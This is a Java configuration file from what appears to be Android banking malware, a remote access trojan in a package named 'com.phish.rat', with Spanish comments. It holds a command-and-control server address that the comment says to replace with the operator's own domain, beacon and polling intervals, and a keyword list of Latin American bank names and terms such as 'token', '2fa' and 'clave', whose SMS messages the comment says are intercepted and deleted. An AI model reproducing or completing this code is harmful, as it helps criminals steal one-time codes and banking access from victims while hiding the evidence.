package com.phish.rat;

public class Config {
    // CAMBIAR ESTO antes de compilar — poné tu dominio de Cloudflare
    public static String C2_SERVER = "http://192.168.1.100:8000";

    // Palabras clave de bancos (los SMS de estas palabras se interceptan y borran)
    public static String[] BANK_KEYWORDS = {
        "banco", "bank", "banc", "transferencia", "transfer",
        "código", "codigo", "token", "2fa", "verificación",
        "verificacion", "seguridad", "alerta", "clave", "contraseña",
        "ingreso", "acceso", "bloqueado", "bloqueo", "desbloqueo",
        "sms", "confirmacion", "confirmación", "compra", "pago",
        "retiro", "giro", "deposito", "depósito", "saldo",
        "santander", "bbva", "chile", "estado", "bci",
        "scotiabank", "itau", "nacion", "nacional", "macro",
        "galicia", "hipotecario", "ciudad", "provincia"
    };

    public static long HEARTBEAT_INTERVAL = 30000; // 30 segundos
    public static long POLL_INTERVAL = 15000; // 15 segundos
}
